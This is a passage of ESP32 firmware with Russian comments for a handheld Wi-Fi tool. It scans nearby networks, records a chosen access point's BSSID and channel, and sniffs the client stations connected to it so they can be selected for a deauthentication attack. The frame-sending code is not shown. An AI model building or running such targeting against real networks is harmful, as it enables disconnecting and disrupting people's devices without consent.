    snprintf(macStr, sizeof macStr, "%02X:%02X:%02X:%02X:%02X:%02X",
             deauthStations[idx].mac[0], deauthStations[idx].mac[1],
             deauthStations[idx].mac[2], deauthStations[idx].mac[3],
             deauthStations[idx].mac[4], deauthStations[idx].mac[5]);
    spr.drawString(macStr, 4, y, 1);
  }

  if (deauthStationCount > VISIBLE) {
    spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
    char info[12];
    snprintf(info, sizeof info, "%d/%d", deauthSelectedStation + 1, deauthStationCount);
    spr.drawString(info, 128, 2, 1);
  }

  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("OK=deauth BACK", 4, 72, 1);
  spr.pushSprite(0, 0);
}

// Открыть список станций для выбранной точки (запускает sniffing)
void openStationList(int netIdx) {
  if (netIdx < 0 || netIdx >= apCount) return;
  deauthTargetNetIdx = netIdx;

  // Сохраняем BSSID и канал целевой точки
  uint8_t* bssid = WiFi.BSSID(netIdx);
  if (bssid) memcpy(deauthTargetBssid, bssid, 6);
  deauthTargetChannel = apChannel[netIdx];  // из кэша скана

  // Сбрасываем список станций
  deauthStationCount = 0;
  deauthSelectedStation = 0;
  memset(deauthStations, 0, sizeof(deauthStations));
  deauthStartTime = millis();

  // Включаем sniffing на канале точки
  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(50);
  startSniffing(deauthTargetChannel);

  curScreen = SCR_DEAUTH_STATIONS;
  drawStationList();
  Serial.printf("Open station list for net %d: ch=%d\n", netIdx, deauthTargetChannel);
}

// Запуск deauth-сканирования из главного меню
void startDeauthScan() {
  Serial.println("Deauth: starting scan...");
  deauthScanMode = true;
  scanInProgress = true;
  scanStart = millis();
  apCount = 0;
  wifiSelected = 0;
  wifiScrollOffset = 0;

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);
  WiFi.scanNetworks(true, true);
  Serial.println("Deauth scan started");

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("Deauth: target", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString("Scanning...", 20, 35, 2);
  spr.pushSprite(0, 0);

  curScreen = SCR_DEAUTH_SCAN;  // ставим ПОСЛЕ запуска скана
}

// ============================ WIFI SCAN ============================
void startWifiScan() {
  Serial.println("Starting WiFi scan...");
  curScreen = SCR_WIFI_SCAN;
  deauthScanMode = false;   // сброс: обычный скан
  scanInProgress = true;
  scanStart = millis();
  apCount = 0;

  WiFi.mode(WIFI_STA);
  WiFi.disconnect();
  delay(100);
  wifiSelected = 0; wifiScrollOffset = 0;
  wifiSelected = 0;
  wifiScrollOffset = 0;
  WiFi.scanNetworks(true, true);
  Serial.println("Scan started");

  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("WiFi Scan", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString("Scanning...", 20, 35, 2);
  spr.pushSprite(0, 0);
}

void handleWifiScan() {
  if (!scanInProgress) return;

  int n = WiFi.scanComplete();
  if (n == WIFI_SCAN_RUNNING) {
    if (millis() - scanStart > 15000) {
      WiFi.scanDelete();
      scanInProgress = false;
      showNoNetworks();
    }
    return;
  }
  if (n == WIFI_SCAN_FAILED) {
    scanInProgress = false;
    showScanFailed();
    return;
  }

  apCount = n;
  int store = (n < 20) ? n : 20;
  for (int i = 0; i < store; i++) {
    String s = WiFi.SSID(i);
    s.toCharArray(apSSIDBuf[i], 33);
    apRSSI[i] = WiFi.RSSI(i);
    apChannel[i] = WiFi.channel(i);
  }
  WiFi.scanDelete();
  scanInProgress = false;
  Serial.printf("Scan done: %d networks\n", n);
  if (deauthScanMode) drawWifiResults();   // заголовок отрисует сам
  else drawWifiResults();
}


void drawWifiResults() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  // Заголовок зависит от режима: обычный скан или выбор цели для deauth
  spr.drawString(deauthScanMode ? "Deauth: target" : "WiFi Networks", 2, 2, 1);

  if (apCount == 0) { showNoNetworks(); return; }

  const int TOP = 14, STEP = 9, VISIBLE = 6;
  
  // Прокрутка: если выбранная сеть perto к концу, сдвигаем
  if (wifiSelected >= VISIBLE) {
    wifiScrollOffset = wifiSelected - VISIBLE + 1;
  } else {
    wifiScrollOffset = 0;
  }

  for (int i = 0; i < VISIBLE; i++) {
    int idx = wifiScrollOffset + i;
    if (idx >= apCount) break;
    int y = TOP + i * STEP;
    
    if (idx == wifiSelected) {
      spr.fillRect(0, y - 1, 160, 10, TFT_WHITE);
      spr.setTextColor(TFT_BLACK, TFT_WHITE);
    } else {
      spr.setTextColor(TFT_WHITE, TFT_BLACK);
    }

    char ssid[16];
    strncpy(ssid, apSSIDBuf[idx], 11);
    ssid[11] = 0;
    spr.drawString(ssid, 4, y, 1);

    char rssiStr[8];
    sprintf(rssiStr, "%d", apRSSI[idx]);
    if (idx == wifiSelected) {
      spr.setTextColor(TFT_BLACK, TFT_WHITE);
    } else {
      spr.setTextColor(TFT_YELLOW, TFT_BLACK);
    }
    spr.drawString(rssiStr, 156 - spr.textWidth(rssiStr, 1), y, 1);
  }

  // Индикатор прокрутки
  if (apCount > VISIBLE) {
    spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
    char info[12];
    sprintf(info, "%d/%d", wifiSelected + 1, apCount);
    spr.drawString(info, 128, 2, 1);
  }
  
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("ENC=scroll BACK", 4, 72, 1);
  spr.pushSprite(0, 0);
}

void handleWifiNav() {
  if (encStep != lastWifiStep) {
    int delta = encStep - lastWifiStep;
    lastWifiStep = encStep;
    wifiSelected = constrain(wifiSelected + delta, 0, apCount - 1);
    drawWifiResults();
  }
}

// Обновление списка станций: перерисовка при появлении новых (sniffer CB
// заполняет массив асинхронно, из loop() рисуем по флагу)
static unsigned long lastStationDraw = 0;
static int lastStationCount = 0;
void tickStationScreen() {
  if (deauthStationCount != lastStationCount) {
    lastStationCount = deauthStationCount;
    deauthSelectedStation = constrain(deauthSelectedStation, 0, deauthStationCount - 1);
    drawStationList();
  }
  // Периодическая перерисовка (индикатор "sniffing", время)
  if (millis() - lastStationDraw > 1000) {
    lastStationDraw = millis();
    if (deauthStationCount == 0) drawStationList();
  }
}

void showNoNetworks() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_CYAN, TFT_BLACK);
  spr.drawString("WiFi Scan", 2, 2, 1);
  spr.setTextColor(TFT_WHITE, TFT_BLACK);
  spr.drawString("No networks", 30, 35, 2);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("BACK", 60, 60, 1);
  spr.pushSprite(0, 0);
}

void showScanFailed() {
  spr.fillSprite(TFT_BLACK);
  spr.setTextColor(TFT_RED, TFT_BLACK);
  spr.drawString("Scan FAILED", 20, 35, 2);
  spr.setTextColor(TFT_DARKGREY, TFT_BLACK);
  spr.drawString("BACK", 60, 60, 1);
  spr.pushSprite(0, 0);
}
